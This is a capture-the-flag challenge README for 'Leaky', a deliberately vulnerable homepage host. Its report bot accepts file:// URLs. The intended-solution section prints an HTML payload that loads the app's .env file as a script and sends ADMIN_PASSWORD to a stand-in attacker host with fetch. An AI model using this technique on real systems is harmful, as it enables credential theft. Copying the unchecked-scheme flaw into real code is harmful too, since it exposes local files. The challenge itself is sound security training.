# Leaky — SSRF-to-local-file-read via admin bot

**Category:** Web · **Difficulty:** Medium · **Author:** osorin

> Leaky is a tiny personal-homepage host. Log in, upload your site and share it with your friends :)

A white-box challenge. Players get the application source, the Dockerfile,
and the entrypoint (everything under `src/`) — login credentials for one of
the non-admin accounts are sitting right there in `main.py`, so there's
nothing to distribute separately. `POST /report` hands an
attacker-supplied URL to a headless-Chrome bot and only validates that it
*ends in* `.html` — it never restricts the *scheme*. Since the bot runs in the
same container as the app, a `file:///opt/app/uploads/<name>.html` URL is a
real, readable path on its own filesystem, and `<script src="../.env">` on
that page is a classic "load a non-JS text file as a script" trick: the
browser fetches the sibling `.env` and executes `ADMIN_PASSWORD="..."` as a
plain JS assignment, which gets exfiltrated out-of-band and used to log in as
`admin`.

## Layout

```
.
├── challenge.yml           # CTFd / ctfcli definition (docker-dynamic)
├── Makefile                # test / solve / stop
├── src/                    # build context = player handout
│   ├── Dockerfile          # python:3-slim + Google Chrome stable
│   ├── docker-compose.yaml # convenience wrapper for local runs
│   ├── .env                # placeholder; overwritten with a random
│   │                       # ADMIN_PASSWORD at image build time
│   ├── requirements.txt
│   ├── main.py             # FastAPI app: auth, upload, report, admin/flag
│   ├── bot.py              # headless-Chrome `visit(url)` used by /report
│   ├── serve.sh
│   └── templates/          # server-rendered pages (index/home/explore/report)
└── writeup/
    ├── README.md           # organizer notes, dependency audit, intended path
    └── solve.py            # reference solver
```

## Architecture

One FastAPI process, no database. A handful of hardcoded accounts, visible
directly in the handed-out `src/main.py`, plus a single `admin` account whose
password is a random 32-character string generated fresh at container build
time and never checked into the source players receive:

```python
users = {
    "admin": {"password": os.getenv("ADMIN_PASSWORD"), "myUploads": []},
    "osorin": {"password": "TyQg9X6rMu", "myUploads": []},
    # ... six more named accounts
}
```

Any authenticated user can `POST /upload` an `.html` file (filename must
match `[A-Za-z0-9]+\.html`, content must be pure ASCII) — it's saved under a
random UUID name in `/opt/app/uploads/` and served back at
`/uploads/<uuid>.html` via `StaticFiles`.

`POST /report` takes a URL and visits it with a real (headless) browser:

```python
@app.post("/report")
def report_page(url: Url):
    report_url = urlunparse((parsed.scheme, parsed.netloc, parsed.path, "", "", ""))
    if not report_url.endswith(".html"):
        return JSONResponse(..., status_code=400)
    if visit(report_url):
        return JSONResponse({"message": "Page Reported."})
```

The only validation is the `.html` suffix — `scheme` is passed through
untouched. `bot.py`'s `visit()` just does `driver.get(url)` with a fresh
headless Chrome instance and no scheme restriction of its own, and critically
runs **inside the same container** as the FastAPI app (same Dockerfile, same
filesystem, imported directly — `from bot import visit`).

## Deploy

```bash
make test                         # ctf docker test . (builds src/, starts an instance)
make solve PORT=<port>            # run the reference solver against it
make stop
```

Locally without ctfcli:

```bash
docker build -t leaky src
docker run --rm -p 4242:4242 --add-host=host.docker.internal:host-gateway leaky
```

or `docker compose up --build` from inside `src/` (the compose file already
sets the `host.docker.internal` mapping the reference solver needs for its
exfil callback during local testing — see `writeup/README.md`).

## Intended solution

1. Log in with any assigned non-admin account (HTTP Basic Auth).
2. Upload a page containing:

   ```html
   <script src="../.env"></script>
   <script>
     fetch("http://ATTACKER_HOST:PORT/leak?pw=" + ADMIN_PASSWORD);
   </script>
   ```

   `<script src="../.env">` is plain subresource loading, not a
   `fetch()`/`XHR` call — it isn't subject to the cross-file restriction
   Chrome applies to `file://` AJAX, so the sibling `.env` file loads and
   executes as JavaScript. `ADMIN_PASSWORD="..."` is already valid JS (a
   global assignment), so the password becomes a readable variable in the
   page.
3. `POST /report` with `{"path": "file:///opt/app/uploads/<uploaded>.html"}`
   — not an `http://` URL. The endpoint never checks the scheme, only that
   the path ends in `.html`.
4. The bot visits that `file://` path with its own filesystem access (it's
   the same container), executes the payload, and the second `<script>` beacons
   the now-global `ADMIN_PASSWORD` out to an attacker-controlled HTTP listener
   — outbound `fetch()` from a `file://` page to a remote origin is
   unrestricted, unlike `file://`-to-`file://` AJAX.
5. Log in as `admin` with the leaked password and `GET /admin/flag`.

`writeup/solve.py` automates all of it:

```bash
python3 writeup/solve.py --connection-info localhost:4242 \
    --username osorin --password TyQg9X6rMu
```

See `writeup/README.md` for the dependency/CVE audit performed before this
event and why the Dockerfile now installs Chrome from Google's own apt repo
instead of a distro-packaged build.
